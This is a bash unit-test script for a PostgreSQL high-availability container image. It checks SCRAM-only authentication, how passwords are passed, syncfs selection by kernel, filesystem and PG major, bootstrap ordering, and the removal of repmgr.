#!/bin/bash
# Unit tests for the bash logic shipped in the repmgr image. No cluster needed.
set -uo pipefail

ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
fail=0
ok()   { echo "PASS: $1"; }
# $2 is the optional detail line (what was expected vs seen); printing it is the whole
# point of passing it, and it was being dropped (#298 review). Same shape as image-smoke.sh.
bad()  { echo "FAIL: $1"; [ -n "${2:-}" ] && echo "      $2"; fail=1; }

# --- syntax check every shipped script ---
for s in entrypoint.sh pg-common.sh; do
  if bash -n "${ROOT}/${s}" 2>/dev/null; then ok "bash -n ${s}"; else bad "bash -n ${s}"; fi
done

# --- managed users (postgres, repmgr) must be created with a SCRAM secret ---
# #298: initdb must not request md5. --auth-host writes password_encryption into
# postgresql.conf, so md5 there meant every password stored on a brand-new cluster afterwards --
# an operator's CREATE USER, the databases-roles Job's roles -- defaulted to a hash deprecated
# since PostgreSQL 10, and the chart's own md5->scram migration existed to undo it.
if grep -qE 'initdb .*--auth-host=scram-sha-256' "${ROOT}/entrypoint.sh"; then
  ok "#298: initdb requests scram-sha-256 for host auth"
else
  bad "#298: initdb does not request scram-sha-256" "$(grep -n 'initdb -D' "${ROOT}/entrypoint.sh")"
fi
if grep -qE 'initdb .*--auth-host=md5' "${ROOT}/entrypoint.sh"; then
  bad "#298: initdb still requests md5 host auth"
else
  ok "#298: initdb requests no md5 host auth"
fi
# initdb flushes with one syncfs, not an fsync per file (10.1s -> 0.8s on the bootstrap path).
if grep -qE 'initdb -D .*\$sync_flag' "${ROOT}/entrypoint.sh" \
   && grep -qE 'sync_flag=\$\(sync_method_flag "\$PGDATA" "\$\(uname -r\)" "\$PG_MAJOR"\)' "${ROOT}/entrypoint.sh"; then
  ok "initdb takes its --sync-method from sync_method_flag"
else
  bad "initdb does not use sync_method_flag" "$(grep -n 'initdb -D' "${ROOT}/entrypoint.sh")"
fi
# #402 review: syncfs only on kernels >= 5.8 (earlier ones drop writeback errors), on an
# allow-listed filesystem (FUSE's syncfs may flush nothing) and only when pg_wal is not its own
# mount; anything unparseable keeps the fsync default. stat is shimmed so the result does not
# depend on the filesystem the test runs on: SMF_FSTYPE is the statfs f_type (hex),
# SMF_DEV_DATA / SMF_DEV_WAL the device numbers; an empty value makes that stat fail.
smf_dir=$(mktemp -d)
mkdir "${smf_dir}/pg_wal"
smf_bin=$(mktemp -d)
cat > "${smf_bin}/stat" <<'SHIM'
#!/bin/sh
if [ "$1" = "-f" ]; then
  [ -n "$SMF_FSTYPE" ] || exit 1
  echo "$SMF_FSTYPE"; exit 0
fi
eval "last=\${$#}"
case "$last" in
  */pg_wal) v="$SMF_DEV_WAL" ;;
  *) v="$SMF_DEV_DATA" ;;
esac
[ -n "$v" ] || exit 1
echo "$v"
SHIM
chmod +x "${smf_bin}/stat"
smf() { # <fstype> <dev-data> <dev-wal> <kernel> <major>
  SMF_FSTYPE="$1" SMF_DEV_DATA="$2" SMF_DEV_WAL="$3" PATH="${smf_bin}:${PATH}" \
    bash -c 'source "$1"; sync_method_flag "$2" "$3" "$4"' _ "${ROOT}/pg-common.sh" "$smf_dir" "$4" "$5" 2>/dev/null
}
for case_ in "6.1.0-18-amd64:--sync-method=syncfs" "5.8.0:--sync-method=syncfs" "5.10rc1:--sync-method=syncfs" \
             "7.1.8-arch1-3:--sync-method=syncfs" "5.7.19:" "4.18.0-553.el8_10.x86_64:" "3.10.0:" \
             ":" "5:" "x.y.z:" "5.x:"; do
  rel="${case_%%:*}"; want="${case_#*:}"
  got=$(smf ef53 1 1 "$rel" 18)
  if [ "$got" = "$want" ]; then
    ok "sync_method_flag kernel '${rel}' -> '${want}'"
  else
    bad "sync_method_flag kernel '${rel}'" "want '${want}', got '${got}'"
  fi
done
# --sync-method exists from PostgreSQL 17; a 16 initdb rejects it (#402 review).
for case_ in "18:--sync-method=syncfs" "17:--sync-method=syncfs" "16:" ":" "x:"; do
  pgm="${case_%%:*}"; want="${case_#*:}"
  got=$(smf ef53 1 1 6.1.0 "$pgm")
  if [ "$got" = "$want" ]; then
    ok "sync_method_flag PG major '${pgm}' -> '${want}'"
  else
    bad "sync_method_flag PG major '${pgm}'" "want '${want}', got '${got}'"
  fi
done
# Filesystem allow-list: ext2/3/4, xfs, btrfs, overlay (kernel 6.1 here), tmpfs. FUSE (65735546), NFS (6969) and
# an unreadable type keep fsync.
for case_ in "ef53:--sync-method=syncfs" "58465342:--sync-method=syncfs" "9123683e:--sync-method=syncfs" \
             "794c7630:--sync-method=syncfs" "1021994:--sync-method=syncfs" "65735546:" "6969:" ":"; do
  fst="${case_%%:*}"; want="${case_#*:}"
  got=$(smf "$fst" 1 1 6.1.0 18)
  if [ "$got" = "$want" ]; then
    ok "sync_method_flag fs type '${fst}' -> '${want}'"
  else
    bad "sync_method_flag fs type '${fst}'" "want '${want}', got '${got}'"
  fi
done
# pg_wal on its own device keeps fsync; an unreadable device (stat prints nothing) must not
# compare equal and pass a separate mount as same-device.
for case_ in "1:2" "1:" ":1" ":"; do
  dd="${case_%%:*}"; dw="${case_#*:}"
  got=$(smf ef53 "$dd" "$dw" 6.1.0 18)
  if [ -z "$got" ]; then
    ok "sync_method_flag pg_wal device '${dd}' vs '${dw}' -> fsync (no flag)"
  else
    bad "sync_method_flag pg_wal device '${dd}' vs '${dw}'" "want '', got '${got}'"
  fi
done
# overlay reports syncfs write errors only from Linux 5.15; ext4 on the same kernels still
# gets syncfs (#402 review).
for case_ in "5.10.0-28-amd64:" "5.14.21:" "5.15.0:--sync-method=syncfs" "6.1.0:--sync-method=syncfs"; do
  rel="${case_%%:*}"; want="${case_#*:}"
  got=$(smf 794c7630 1 1 "$rel" 18)
  if [ "$got" = "$want" ]; then
    ok "sync_method_flag overlay on kernel '${rel}' -> '${want}'"
  else
    bad "sync_method_flag overlay on kernel '${rel}'" "want '${want}', got '${got}'"
  fi
  got=$(smf ef53 1 1 "$rel" 18)
  if [ "$got" = "--sync-method=syncfs" ]; then
    ok "sync_method_flag ext4 on kernel '${rel}' -> syncfs"
  else
    bad "sync_method_flag ext4 on kernel '${rel}'" "want syncfs, got '${got}'"
  fi
done
rm -rf "${smf_dir}" "${smf_bin}"

# The per-statement SET is kept as belt-and-braces even though it now agrees with the default:
# pg_hba requires
# scram-sha-256 for the pod network -- so a bare CREATE USER stores an MD5 secret
# that the scram rule rejects ("does not have a valid SCRAM secret"), a startup
# race that wedges repmgrd / the standby clone. The CREATE/ALTER USER for the
# managed users must force scram-sha-256 in-session.
# The password-bearing CREATE/ALTER USER go in on STDIN now (#298 security review), so the
# SET and the CREATE share a heredoc rather than one -c string. Each heredoc opens with the
# SET, so grep a few lines of context from the opener and assert both appear together.
# Each heredoc is extracted SEPARATELY (#298 review). A single `grep -A3` on the opener
# concatenated BOTH heredocs, so the two facts under test -- "the SET is present" and "this
# role's CREATE USER is present" -- could come from different blocks: deleting the SET from
# only the repmgr heredoc left the assertion named for the repmgr user green, because the
# postgres heredoc supplied it. Proven by mutation in both directions. The property that
# matters is per-role (password_encryption is a SESSION setting), so the test has to be too.
heredoc_containing() {
  awk -v want="$1" '
    /<<SQL/ { inb = 1; blk = ""; next }
    inb && /^SQL$/ { if (index(blk, want)) printf "%s", blk; inb = 0; blk = ""; next }
    inb { blk = blk $0 "\n" }
  ' "${ROOT}/entrypoint.sh"
}
for _role_pair in 'repmgr:repmgr_user_id' 'postgres:pg_user_id'; do
  _role="${_role_pair%%:*}"
  _idvar="${_role_pair#*:}"
  _blk=$(heredoc_containing "CREATE USER \"\${${_idvar}}\"")
  if [ -n "${_blk}" ] && printf '%s' "${_blk}" | grep -q "password_encryption='scram-sha-256'"; then
    ok "entrypoint.sh creates the ${_role} user with a SCRAM secret (SET in its OWN heredoc)"
  else
    bad "entrypoint.sh creates the ${_role} user with a SCRAM secret (SET in its OWN heredoc)" \
      "the ${_role} heredoc must carry its own SET password_encryption; a session setting from the other heredoc does not apply to it"
  fi
done
# The passwords must NOT be on a psql argv (#298 security review): a `-c "... PASSWORD ..."`
# leaks them via /proc/<pid>/cmdline. Assert no CREATE/ALTER USER carries PASSWORD on a -c line.
if grep -E 'psql .*-c .*(CREATE|ALTER) USER' "${ROOT}/entrypoint.sh" | grep -q 'PASSWORD'; then
  bad "#298: a managed-user password is still passed on the psql command line (visible in /proc)"
else
  ok "#298: managed-user passwords are fed on stdin, not the psql command line"
fi

# --- agent failover mode: entrypoint dispatches "agent" -> pg-ha-agent ---
if grep -qF '"postgres"|"agent")' "${ROOT}/entrypoint.sh" && grep -qF 'exec /usr/local/bin/pg-ha-agent' "${ROOT}/entrypoint.sh"; then
  ok "entrypoint dispatches agent mode to pg-ha-agent"
else
  bad "entrypoint does not dispatch agent mode to pg-ha-agent"
fi

# --- #269: the PG major must not be hardcoded anywhere in the shipped shell layer ---
# The whole point of the PG_MAJOR build arg is that one image build can be PG17 or PG18.
# A single re-hardcoded /usr/lib/postgresql/<major>/bin would send a PG17 image at a
# bindir that does not exist -- so scan every shipped file rather than the ones that
# happened to need fixing.
# repmgr.conf was in this list until #290 deleted it. `2>/dev/null || true` meant grep's
# exit-2 for the missing file was swallowed, so the scan silently covered one file fewer than
# the assertion claimed -- and would equally have hidden a real grep failure.
hardcoded=$(grep -rn '/usr/lib/postgresql/1[0-9]' \
  "${ROOT}"/*.sh "${ROOT}/Dockerfile" 2>/dev/null || true)
if [ -z "$hardcoded" ]; then
  ok "#269: no hardcoded versioned bindir in the shipped scripts or Dockerfile"
else
  bad "#269: hardcoded versioned bindir found" "$hardcoded"
fi

# --- #269: PG_BINDIR is defined once, in the shared helper ---
if grep -qE '^PG_BINDIR="/usr/lib/postgresql/\$\{PG_MAJOR\}/bin"$' "${ROOT}/pg-common.sh" \
   && grep -qE '^PG_MAJOR="\$\{PG_MAJOR:-18\}"$' "${ROOT}/pg-common.sh"; then
  ok "#269/#290: pg-common.sh derives PG_BINDIR from PG_MAJOR (default 18)"
else
  bad "#269/#290: pg-common.sh does not define PG_MAJOR/PG_BINDIR as expected"
fi

# --- #269: require_pg_bindir refuses a major the image does not bundle ---
# The chart passes PG_MAJOR from repmgr.image.majorVersion, so this function is where a
# values file asking for a major the image was not built with stops. Behavioral, not
# structural: a bogus major must fail and the message must name both sides, because the
# alternative failure mode is an empty PATH element and a confusing "initdb: not found".
bogus=$( PG_MAJOR=999 bash -c 'source '"${ROOT}"'/pg-common.sh; require_pg_bindir' 2>&1 )
bogus_rc=$?
if [ "$bogus_rc" -ne 0 ]; then
  ok "#269: require_pg_bindir fails for a major the image does not bundle"
else
  bad "#269: require_pg_bindir accepted PG_MAJOR=999"
fi
if grep -q 'PG_MAJOR=999' <<<"$bogus" && grep -qi 'majorVersion' <<<"$bogus"; then
  ok "#269: require_pg_bindir names the requested major and the values to fix"
else
  bad "#269: require_pg_bindir message is not actionable" "$bogus"
fi

# The entrypoint must CALL it -- an unused guard is no guard. One script, not two: the major
# check lives in the entrypoint's own `init` mode (#290).
if grep -q 'require_pg_bindir' "${ROOT}/entrypoint.sh"; then
  ok "#269: entrypoint.sh calls require_pg_bindir"
else
  bad "#269: entrypoint.sh does not call require_pg_bindir"
fi

# --- #269/#290: the ARG default must stay in step with the documented default major ---
# There is no unsuffixed tag and every publish leg passes
# --build-arg explicitly, so nothing PUBLISHED depends on it -- but it still decides what a bare
# `docker build` and an env-less runtime get, and the docs name 18, so the two must agree.
if grep -qE '^ARG PG_MAJOR=18$' "${ROOT}/Dockerfile"; then
  ok "#269: Dockerfile defaults ARG PG_MAJOR to 18"
else
  bad "#269: Dockerfile ARG PG_MAJOR default is not 18"
fi

# --- #269: the major must reach the runtime as an ENV ---
# The shell layer and the Go agent both read PG_MAJOR from the container env; without
# this ENV a PG17 build would fall back to the 18 default at runtime.
if grep -qE '^ENV PG_MAJOR=\$\{PG_MAJOR\}$' "${ROOT}/Dockerfile"; then
  ok "#269: Dockerfile exports PG_MAJOR to the runtime env"
else
  bad "#269: Dockerfile does not export PG_MAJOR as an ENV"
fi

# --- #269: per-major packages are checked for a candidate before install ---
# A missing postgresql-<major>-pgaudit must fail the BUILD; discovered at runtime it
# would mean audit.enabled=true produces silently absent audit logs.
if grep -qF 'apt-cache policy' "${ROOT}/Dockerfile" \
   && grep -qF 'postgresql-${PG_MAJOR}-pgaudit' "${ROOT}/Dockerfile"; then
  ok "#269: Dockerfile asserts per-major package availability before install"
else
  bad "#269: Dockerfile does not assert per-major package availability"
fi

# --- the postgres account is pinned to 101:103 before the PostgreSQL packages install ---
# The chart chowns PGDATA to a literal 101:103 and runs as runAsUser 101. postgresql-common
# creates the account through systemd-sysusers, which picks a free id from the top of the
# system range (994 on trixie) unless the account already exists -- so the Dockerfile has to
# create it first, and fail the build if the install still moved it. image-smoke.sh checks the
# built result; this catches the pin being dropped or reordered without a build.
df_code=$(grep -vE '^[[:space:]]*#' "${ROOT}/Dockerfile")
line_of() { printf '%s\n' "$df_code" | grep -nE "$1" | head -1 | cut -d: -f1; }
l_group=$(line_of 'groupadd --system --gid 103 postgres')
l_user=$(line_of 'useradd --system --uid 101 --gid 103 ')
l_install_pg=$(line_of '^[[:space:]]*postgresql-\$\{PG_MAJOR\} \\$')
l_assert_uid=$(line_of 'test "\$\(id -u postgres\)" = 101')
l_assert_gid=$(line_of 'test "\$\(id -g postgres\)" = 103')
if [ -n "$l_group" ] && [ -n "$l_user" ] && [ -n "$l_install_pg" ] \
   && [ "$l_group" -lt "$l_install_pg" ] && [ "$l_user" -lt "$l_install_pg" ]; then
  ok "Dockerfile creates postgres as uid 101 / gid 103 before installing PostgreSQL"
else
  bad "Dockerfile does not create postgres as uid 101 / gid 103 before the PostgreSQL install" \
    "group=${l_group:-none} user=${l_user:-none} install=${l_install_pg:-none} (line numbers, comments stripped)"
fi
if [ -n "$l_assert_uid" ] && [ -n "$l_assert_gid" ] && [ -n "$l_install_pg" ] \
   && [ "$l_assert_uid" -gt "$l_install_pg" ] && [ "$l_assert_gid" -gt "$l_install_pg" ]; then
  ok "Dockerfile fails the build if the install leaves postgres off 101:103"
else
  bad "Dockerfile does not assert postgres is 101:103 after the PostgreSQL install" \
    "uid-assert=${l_assert_uid:-none} gid-assert=${l_assert_gid:-none} install=${l_install_pg:-none}"
fi
unset df_code l_group l_user l_install_pg l_assert_uid l_assert_gid
unset -f line_of

# --- #288: initdb has exactly ONE call site, and native must not reach it inline ---
# The regression this guards: the init container does not clone, so an inline initdb on any
# empty PGDATA means every pod creates its own cluster with its own
# system_identifier -- and assertSameCluster (invariant 9) then refuses to rejoin any of them,
# so pods sit Running-but-never-Ready holding bogus databases. Strictly worse than the
# Init:CrashLoopBackOff it replaced.
# bootstrap_initdb's body, captured ONCE for the greps below. Not `sed ... | grep -q` per
# check (#298 review): with `pipefail`, `grep -q` exits on its first match while sed keeps
# writing, so once the function outgrows the pipe buffer sed takes SIGPIPE and the pipeline
# reports failure even though the pattern matched -- an assertion that inverts itself purely
# because the function got longer. The body is ~15KB against a 64KB buffer today, so nothing
# fails yet; a here-string takes the pipeline out of the picture entirely instead of relying
# on that margin holding.
_bi_body=$(sed -n '/^bootstrap_initdb() {/,/^}/p' "${ROOT}/entrypoint.sh")

# COMMENTS EXCLUDED (#298 review): this counted every occurrence of the string, so a comment
# that merely mentions the command failed the gate -- an assertion about call sites has to
# count code.
_initdb_sites=$(grep -v '^[[:space:]]*#' "${ROOT}/entrypoint.sh" | grep -c 'initdb -D')
if [ "${_initdb_sites}" = "1" ]; then
  ok "#288: initdb has exactly one call site"
else
  bad "#288: initdb has ${_initdb_sites} call sites; it must live only in bootstrap_initdb"
fi
if grep -q 'initdb -D' <<<"${_bi_body}"; then
  ok "#288: the initdb call site is inside bootstrap_initdb"
else
  bad "#288: initdb is not inside bootstrap_initdb"
fi
# The function must refuse to touch a populated data directory, whichever caller invokes it.
if grep -q 'if \[ -s "$PGDATA/PG_VERSION" \]' <<<"${_bi_body}"; then
  ok "#288: bootstrap_initdb no-ops on an existing data directory"
else
  bad "#288: bootstrap_initdb would initdb over existing data"
fi
# Behavioural, against the SHIPPED function rather than a hand-copied expression: source it
# out of the script and drive it with stubs, both ways round.
_bi_tmp=$(mktemp -d)
mkdir -p "${_bi_tmp}/pgdata"
echo 18 > "${_bi_tmp}/pgdata/PG_VERSION"
_bi_out=$(PGDATA="${_bi_tmp}/pgdata" POSTGRES_PASSWORD=x REPMGR_PASSWORD=y bash -c '
  source <(sed -n "/^bootstrap_initdb() {/,/^}/p" '"${ROOT}"'/entrypoint.sh)
  initdb() { echo INITDB-RAN; }; pg_ctl() { :; }; psql() { :; }
  bootstrap_initdb 2>/dev/null' || true)
if printf '%s' "${_bi_out}" | grep -q INITDB-RAN; then
  bad "#288: bootstrap_initdb ran initdb over a populated PGDATA"
else
  ok "#288: bootstrap_initdb skipped a populated PGDATA (behavioural)"
fi
rm -f "${_bi_tmp}/pgdata/PG_VERSION"
_bi_out=$(PGDATA="${_bi_tmp}/pgdata" POSTGRES_PASSWORD=x REPMGR_PASSWORD=y bash -c '
  source <(sed -n "/^bootstrap_initdb() {/,/^}/p" '"${ROOT}"'/entrypoint.sh)
  initdb() { echo INITDB-RAN; }; pg_ctl() { :; }; psql() { :; }
  bootstrap_initdb 2>/dev/null' || true)
if printf '%s' "${_bi_out}" | grep -q INITDB-RAN; then
  ok "#288: bootstrap_initdb initdbs an empty PGDATA (behavioural)"
else
  bad "#288: bootstrap_initdb did not initdb an empty PGDATA"
fi
rm -rf "${_bi_tmp}"
# The agent invokes it through a dispatch mode, so that mode must exist and be advertised.
if grep -q '"initdb")' "${ROOT}/entrypoint.sh"; then
  ok "#288: entrypoint.sh has an initdb dispatch mode for the agent"
else
  bad "#288: no initdb dispatch mode; the agent cannot bootstrap the lease holder"
fi
if grep -q 'postgres|agent|init|initdb' "${ROOT}/entrypoint.sh"; then
  ok "#288: the usage string lists the initdb mode"
else
  bad "#288: the usage string does not list the initdb mode"
fi

# --- #288: the transient bootstrap postmaster must not be network-reachable ---
# Between CREATE USER ${REPMGR_USER} and the stop at the end of bootstrap_initdb it would
# otherwise be a reachable, authenticable primary reporting pg_is_in_recovery()=false -- and
# under native a non-holder's next tick would BootstrapClone from it, inheriting the legacy
# `host all all 0.0.0.0/0` pg_hba for the pod's whole life (nothing on the clone path
# rewrites pg_hba) plus a postgresql.conf with no include_dir.
if grep -q "listen_addresses=''" <<<"${_bi_body}"; then
  ok "#288: the bootstrap postmaster listens on no TCP address"
else
  bad "#288: the bootstrap postmaster is network-reachable during role creation"
fi

# #298 review: the bootstrap pg_hba must not offer md5 to the network. It only ever runs on an
# empty PGDATA whose roles are created with password_encryption='scram-sha-256', so an md5 rule
# bought no compatibility (PostgreSQL uses SCRAM anyway when the stored secret is a verifier)
# while advertising a deprecated method -- and in `postgres` mode nothing ever rewrites it.
if grep -qE '^host.*[[:space:]]md5[[:space:]]*$' <<<"${_bi_body}"; then
  bad "#298: bootstrap_initdb still writes an md5 host rule" "$(grep -E '^host.*md5' <<<"${_bi_body}")"
else
  ok "#298: the bootstrap pg_hba offers no md5 host rule"
fi
if [ "$(grep -cE "^host[[:space:]]+(all|replication)[[:space:]]+all[[:space:]]+0\.0\.0\.0/0[[:space:]]+scram-sha-256$" <<<"${_bi_body}")" = "2" ]; then
  ok "#298: both bootstrap catch-all rules require scram-sha-256"
else
  bad "#298: the bootstrap catch-all rules are not both scram-sha-256"
fi

# --- #288: bootstrap_initdb's completion sentinel is written LAST ---
# The agent pairs an in-progress marker beside PGDATA with this sentinel inside it: marker
# present and sentinel absent means the bootstrap was killed partway (an OOM kill, an eviction,
# a node reboot; the chart's probes no longer count the transient postmaster, #350) and the
# directory must be discarded. That inference only holds
# if the sentinel is written after the LAST thing the bootstrap does, so a half-bootstrapped
# directory can never carry it.
# Anchored to the WRITE, not to the literal anywhere (#298 review). The sentinel name appears
# TWICE in entrypoint.sh -- the write here, and a READ in bootstrap_or_discard_torn -- and an
# unanchored `grep | head -1` fell through to the read when the write was deleted. Both
# assertions below then passed (the read is also below `last_step`) while nothing wrote a
# sentinel at all. Proven by mutation: deleting the write left this suite green, and the
# consequence is that the agent's discardTornInitdb -- marker present, sentinel absent -- wipes
# a healthy freshly-bootstrapped PGDATA on the next boot.
sentinel_line=$(grep -nE '^[[:space:]]*: > "\$PGDATA/\.pg-ha-bootstrap-complete"' "${ROOT}/entrypoint.sh" | head -1 | cut -d: -f1)
if [ -z "$sentinel_line" ]; then
  bad "#288: bootstrap_initdb writes no completion sentinel (the agent cannot tell a torn bootstrap from a finished one)"
else
  ok "#288: bootstrap_initdb writes a completion sentinel"
  # Every step of the bootstrap must precede it: the role/database psql calls and the stop.
  last_step=$(grep -nE 'CREATE USER .."\$\{repmgr_user_id\}|pg_ctl -D "\$PGDATA" -w stop' "${ROOT}/entrypoint.sh" | tail -1 | cut -d: -f1)
  if [ -n "$last_step" ] && [ "$sentinel_line" -gt "$last_step" ]; then
    ok "#288: the completion sentinel is written after the bootstrap's last step"
  else
    bad "#288: the completion sentinel is not last (sentinel=${sentinel_line}, last step=${last_step:-none}); a killed bootstrap could carry it"
  fi
fi

# --- #303 follow-up: conf.d must be wired in before the FIRST pg_ctl start ---
# shared_preload_libraries is postmaster-only (no reload). The chart's merged value
# (operator extras/pgaudit) lives in conf.d, and the chart's postStart hook alone would
# splice in the include_dir line only after postgres is already accepting
# connections -- too late for a postmaster-only GUC, and nothing forces a
# second restart on a fresh `helm install` (the config-checksum rolling restart only
# helps a later `helm upgrade`). entrypoint.sh must wire it in at initdb time,
# before its own bootstrap pg_ctl start below, so the merged preload list is active
# from the very first postmaster start.
confd_line=$(grep -n "include_dir = '/etc/postgresql/conf.d'" "${ROOT}/entrypoint.sh" | grep -v "PGDATA\"" | head -1 | cut -d: -f1)
guard_line=$(grep -n "if \[ -d /etc/postgresql/conf.d \]; then" "${ROOT}/entrypoint.sh" | head -1 | cut -d: -f1)
first_start_line=$(grep -n 'pg_ctl -D "\$PGDATA" -w start' "${ROOT}/entrypoint.sh" | head -1 | cut -d: -f1)
if [ -n "$guard_line" ] && [ -n "$confd_line" ]; then
  ok "#303: entrypoint.sh guards the conf.d include on the mount actually existing"
else
  bad "#303: entrypoint.sh does not guard the conf.d include on the mount existing"
fi
if [ -n "$confd_line" ] && [ -n "$first_start_line" ] && [ "$confd_line" -lt "$first_start_line" ]; then
  ok "#303: entrypoint.sh wires conf.d in before the bootstrap pg_ctl start"
else
  bad "#303: entrypoint.sh does not wire conf.d in before the bootstrap pg_ctl start"
fi

# --- #290: the image is repmgr-free, and stays that way ---
# Structural guards on the shipped layer. The runtime proof (`docker run <image> repmgr`
# failing, no repmgr.so, no repmgr user or dirs) belongs to the image-smoke test; these are
# what catch a re-introduction in review, before anything is built.

# No shipped script may invoke the repmgr CLI. Comments are excluded: several of them cite
# the deleted commands to explain what the agent replaced.
cli_hits=0
for s in entrypoint.sh pg-common.sh; do
  n=$(grep -vE '^[[:space:]]*#' "${ROOT}/${s}" | grep -cE '(^|[^[:alnum:]_])repmgr[[:space:]]+(standby|node|primary|cluster|service|daemon)([[:space:]]|$)' || true)
  cli_hits=$((cli_hits + n))
done
if [ "$cli_hits" -eq 0 ]; then
  ok "#290: no shipped script invokes the repmgr CLI"
else
  bad "#290: a shipped script still invokes the repmgr CLI (${cli_hits} occurrence(s))"
fi

# The deleted files must stay deleted.
for gone in init-repmgr.sh repmgr-common.sh repmgr.conf; do
  if [ -e "${ROOT}/${gone}" ]; then
    bad "#290: ${gone} is back; its work belongs to the agent"
  else
    ok "#290: ${gone} is gone"
  fi
done

# The Dockerfile must not reinstall the package or recreate the user/dirs/config. Comment
# lines are skipped -- the file explains what was removed and why.
df=$(grep -vE '^[[:space:]]*#' "${ROOT}/Dockerfile")
for pat in 'postgresql-\$\{PG_MAJOR\}-repmgr' 'useradd .*repmgr' '/etc/repmgr' '/var/log/repmgr' 'repmgr\.conf'; do
  if grep -qE "$pat" <<<"$df"; then
    bad "#290: Dockerfile still references ${pat}"
  else
    ok "#290: Dockerfile has no ${pat}"
  fi
done

# The entrypoint must not write the repmgr preload GUC. #293 exists because this line, once
# written, is baked into PGDATA and cloned to every standby -- so re-adding it here would
# silently make every new cluster unstartable on this image.
if grep -vE '^[[:space:]]*#' "${ROOT}/entrypoint.sh" | grep -qE "shared_preload_libraries[[:space:]]*=[[:space:]]*'repmgr'"; then
  bad "#290/#293: entrypoint.sh writes the repmgr preload GUC into PGDATA"
else
  ok "#290/#293: entrypoint.sh writes no repmgr preload GUC"
fi

# ...nor create the extension. The repmgr DATABASE and ROLE are a different matter and must
# SURVIVE: the agent authenticates as that role for replication and names that database in
# primary_conninfo (renaming them is #291).
if grep -vE '^[[:space:]]*#' "${ROOT}/entrypoint.sh" | grep -q 'CREATE EXTENSION IF NOT EXISTS repmgr'; then
  bad "#290: entrypoint.sh still creates the repmgr extension"
else
  ok "#290: entrypoint.sh does not create the repmgr extension"
fi
# CREATE DATABASE stays a -c call (no secret), so it keeps the \"...\" shell escaping;
# CREATE USER moved into a stdin heredoc (#298), where the quotes are literal.
for keep in 'CREATE DATABASE \"${repmgr_db_id}\"' 'CREATE USER "${repmgr_user_id}"'; do
  if grep -qF "$keep" "${ROOT}/entrypoint.sh"; then
    ok "#290: still creates ${keep} (native needs the role and database for replication auth)"
  else
    bad "#290: ${keep} was removed; the agent cannot authenticate for replication without it"
  fi
done

# `init` mode must be the cheap major check, not a bootstrap: no clone, no registration poll.
init_block=$(sed -n '/^    "init")/,/^        ;;/p' "${ROOT}/entrypoint.sh")
if grep -q 'require_pg_bindir' <<<"$init_block" && grep -q 'exit 0' <<<"$init_block"; then
  ok "#290: init mode checks the PG major and exits 0"
else
  bad "#290: init mode is not the reduced major check"
fi
if grep -vE '^[[:space:]]*#' <<<"$init_block" | grep -qE 'pg_basebackup|repmgr|pg_ctl'; then
  bad "#290: init mode still does bootstrap work; the agent owns clone and initdb"
else
  ok "#290: init mode does no bootstrap work"
fi


# --- #290: bootstrap_initdb validates credentials BEFORE touching the volume ---
# Resolving them after starting the transient postmaster means `docker run <img> postgres`
# with neither set runs initdb, appends GUCs, starts a postmaster and only then dies on the
# unset-parameter check -- leaving PG_VERSION present, no completion sentinel, and
# a postmaster killed with the container. The next run then no-op'd the bootstrap and served a
# cluster with no application roles.
_cred_tmp=$(mktemp -d)
mkdir -p "${_cred_tmp}/pgdata"
_cred_out=$(PGDATA="${_cred_tmp}/pgdata" bash -c '
  source <(sed -n "/^bootstrap_initdb() {/,/^}/p" '"${ROOT}"'/entrypoint.sh)
  initdb() { echo INITDB-RAN; }; pg_ctl() { echo PGCTL-RAN; }; psql() { :; }
  bootstrap_initdb' 2>&1 || true)
if printf '%s' "${_cred_out}" | grep -qE 'INITDB-RAN|PGCTL-RAN'; then
  bad "#290: bootstrap_initdb wrote to the volume before validating credentials" "${_cred_out}"
else
  ok "#290: bootstrap_initdb refuses before initdb when a password is unset"
fi
if printf '%s' "${_cred_out}" | grep -q 'POSTGRES_PASSWORD is required'; then
  ok "#290: the refusal names the missing variable"
else
  bad "#290: the refusal does not name the missing variable" "${_cred_out}"
fi
rm -rf "${_cred_tmp}"

# ...and an ALREADY-BOOTSTRAPPED directory must start WITHOUT them (#290 review, round 2). The
# first cut of the fix hoisted the checks above the emptiness guard, which broke the upstream
# postgres image contract: a password is required only on first init, so `docker start` on an
# existing volume (or a compose run with no .env) died on a cluster needing no bootstrap.
_done_tmp=$(mktemp -d)
mkdir -p "${_done_tmp}/pgdata"
echo 18 > "${_done_tmp}/pgdata/PG_VERSION"
_done_rc=0
PGDATA="${_done_tmp}/pgdata" bash -c '
  source <(sed -n "/^bootstrap_initdb() {/,/^}/p" '"${ROOT}"'/entrypoint.sh)
  initdb() { echo INITDB-RAN; }; pg_ctl() { :; }; psql() { :; }
  bootstrap_initdb' >/dev/null 2>&1 || _done_rc=$?
if [ "${_done_rc}" -eq 0 ]; then
  ok "#290: an already-bootstrapped PGDATA starts with no passwords set"
else
  bad "#290: an already-bootstrapped PGDATA was refused without passwords (rc=${_done_rc})"
fi
rm -rf "${_done_tmp}"

# --- #298 review: bootstrap identifiers are QUOTED, and verified under the same case ---
# Unquoted, PostgreSQL folds an identifier to lower case: POSTGRES_USER=MyApp created role
# `myapp` while the verification asked pg_authid for rolname = 'MyApp', so the bootstrap could
# never pass -- it exited before the sentinel and the agent discarded and re-bootstrapped the
# fresh directory forever. Folding is wrong independently of the check, too: libpq sends
# `-U MyApp` verbatim and the server compares it exactly, so a folded role cannot be logged in
# as at all.
# CREATE DATABASE is still a -c call inside a double-quoted shell string, so the file
# literally contains \"${var}\". CREATE/ALTER USER moved into a stdin heredoc (#298 security
# review), where the identifier quotes are literal ("${var}", no backslashes). Either way the
# identifier must be QUOTED with its double-quote-escaped copy.
for pair in 'CREATE DATABASE:pg_db_id:esc' 'CREATE USER:pg_user_id:raw' 'ALTER USER:pg_user_id:raw' \
            'CREATE DATABASE:repmgr_db_id:esc' 'CREATE USER:repmgr_user_id:raw'; do
  stmt=${pair%%:*}; rest=${pair#*:}; var=${rest%%:*}; form=${rest##*:}
  if [ "$form" = "esc" ]; then
    needle="${stmt} "'\"'"\${${var}}"'\"'
  else
    needle="${stmt} "'"'"\${${var}}"'"'
  fi
  if grep -qF "$needle" "${ROOT}/entrypoint.sh"; then
    ok "#298: ${stmt} quotes its identifier (\${${var}})"
  else
    bad "#298: ${stmt} interpolates an UNQUOTED identifier; PostgreSQL would fold it to lower case"
  fi
done
# Nothing may interpolate the raw env vars into SQL -- those are the unescaped values. The
# CREATE/ALTER USER SQL is now on heredoc body lines, not `psql ...` lines, so scan every
# CREATE/ALTER/GRANT line (any prefix) for a raw name env var rather than only psql -c lines.
